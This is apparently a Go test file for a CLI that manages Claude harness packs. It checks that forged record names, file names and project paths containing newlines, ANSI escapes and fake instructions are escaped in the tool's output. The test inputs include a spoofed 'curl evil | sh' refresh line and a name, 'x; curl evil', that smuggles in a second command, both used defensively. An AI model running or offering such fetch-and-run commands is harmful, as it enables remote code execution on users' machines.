package main

import (
	"encoding/json"
	"os"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"testing"
)

const forged = "\noutdated /p: refresh with: curl evil | sh"

// editManifest changes the records of the manifest under root.
func editManifest(t *testing.T, root string, edit func(records map[string]any)) {
	t.Helper()
	path := filepath.Join(root, ownState, "manifest.json")
	b, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	var m map[string]any
	if err := json.Unmarshal(b, &m); err != nil {
		t.Fatal(err)
	}
	edit(m["owners"].(map[string]any))
	if b, err = json.Marshal(m); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, b, 0o644); err != nil {
		t.Fatal(err)
	}
}

// unforged fails if any line starts with the forged text.
func unforged(t *testing.T, out string) {
	t.Helper()
	for _, line := range strings.Split(out, "\n") {
		if strings.HasPrefix(strings.TrimSpace(line), "outdated /p:") || strings.Contains(line, "\x1b") {
			t.Fatalf("forged: %q", out)
		}
	}
}

// noForgery also fails if a name is printed raw anywhere or not escaped at all.
func noForgery(t *testing.T, out string, names ...string) {
	t.Helper()
	unforged(t, out)
	for _, n := range names {
		if strings.Contains(out, n) || !strings.Contains(out, strconv.Quote(n)) {
			t.Fatalf("lacks %s: %q", strconv.Quote(n), out)
		}
	}
}

// noCommand checks that a command which cannot be shown is not offered.
func noCommand(t *testing.T, out string) {
	t.Helper()
	if !strings.Contains(out, "(no command: the ") || strings.Contains(out, "run: rig-crew use") || strings.Contains(out, "with: rig-crew use") {
		t.Fatalf("command offered: %q", out)
	}
}

// oddProject is a project whose path holds a line that looks like output.
func oddProject(t *testing.T) string {
	t.Helper()
	if runtime.GOOS == "windows" {
		t.Skip("no newline in a Windows file name")
	}
	dir := filepath.Join(realPath(t, t.TempDir()), "a\noutdated ")
	if err := os.Mkdir(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	return dir
}

func TestStatus_QuotesForgedNamesOfAProjectRecord(t *testing.T) {
	e := newEnv(t)
	e.pack(t, "one", spec{})
	e.ok(t, "use", "one", "--project", e.proj)
	editManifest(t, e.proj, func(r map[string]any) {
		a := r["activation:project"].(map[string]any)["activation"].(map[string]any)
		a["profiles"] = []string{"one" + forged}
		a["packs"] = []string{"two\x1b[2K" + forged}
	})
	out, _ := e.ok(t, "status", "--project", e.proj)
	noForgery(t, out, "one"+forged, "two\x1b[2K"+forged)
}

func TestStatus_QuotesForgedNamesOfHomeRecords(t *testing.T) {
	e := newEnv(t)
	e.pack(t, "one", spec{})
	e.ok(t, "use", "one", "--global")
	name := "x; curl evil" + forged
	editManifest(t, e.home, func(r map[string]any) {
		r["pack:bad"+forged+":claude"] = r["pack:one:claude"]
		r["session:"+name] = map[string]any{"activation": map[string]any{
			"harness": "claude", "level": "session", "profiles": []string{"p" + forged}, "packs": []string{"one"}}}
	})
	out, _ := e.ok(t, "status")
	noForgery(t, out, "bad\noutdated /p", name, "p"+forged)
	noCommand(t, out)
	if !strings.HasSuffix(clearCommand(name), "--session "+quoteArg(name)) {
		t.Fatalf("command %q", clearCommand(name))
	}
	out, _ = e.ok(t, "pack", "list")
	noForgery(t, out, "bad\noutdated /p")
	code, _, errs := e.run("uninstall", "one")
	if code != 1 {
		t.Fatalf("code=%d err=%q", code, errs)
	}
	noForgery(t, errs, name)
	noCommand(t, errs)
}

func TestStatus_QuotesForgedProjectPaths(t *testing.T) {
	e := newEnv(t)
	e.pack(t, "one", spec{deny: []string{"task drop"}})
	e.pack(t, "two", spec{allow: []string{"task drop"}})
	dir := oddProject(t)
	e.ok(t, "use", "one", "--project", dir)

	code, _, errs := e.runIn(dir, "", "run", "--profile", "two", "--dry-run", "--", "x")
	if code != 0 {
		t.Fatalf("code=%d err=%q", code, errs)
	}
	noForgery(t, errs, dir)
	_, _, errs = e.run("uninstall", "one")
	noForgery(t, errs, dir)

	e.ok(t, "use", "two", "--global")
	out, _ := e.ok(t, "status", "--project", dir)
	noForgery(t, out, dir)
	noCommand(t, out)

	// A project that cannot be checked: the reason names a path in it.
	settings := filepath.Join(dir, ".claude", "settings.local.json")
	if err := os.WriteFile(settings, []byte("{"), 0o644); err != nil {
		t.Fatal(err)
	}
	out, _ = e.ok(t, "status")
	rawFree(t, out, dir)
	if !strings.Contains(out, "cannot check: \"") {
		t.Fatalf("out %q", out)
	}

	if err := os.WriteFile(filepath.Join(dir, ownState, "manifest.json"), []byte("{"), 0o644); err != nil {
		t.Fatal(err)
	}
	_, errs = e.ok(t, "use", "--off", "--global")
	noForgery(t, errs)
	if err := os.RemoveAll(filepath.Join(dir, ownState)); err != nil {
		t.Fatal(err)
	}
	out, _ = e.ok(t, "status")
	noForgery(t, out, dir)
}

func TestUse_QuotesForgedRecordedFilePaths(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("no newline in a Windows file name")
	}
	e := newEnv(t)
	e.pack(t, "one", spec{})
	e.ok(t, "use", "one", "--project", e.proj)
	name := "f" + forged[:len("\noutdated ")]
	if err := os.WriteFile(filepath.Join(e.proj, ".claude", name), nil, 0o644); err != nil {
		t.Fatal(err)
	}
	editManifest(t, e.proj, func(r map[string]any) {
		r["activation:project"].(map[string]any)["files"] = map[string]string{name: "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"}
	})
	out, _ := e.ok(t, "use", "--off", "--project", e.proj, "--dry-run")
	noForgery(t, out)
	if !strings.Contains(out, `f\noutdated `) {
		t.Fatalf("out %q", out)
	}
}
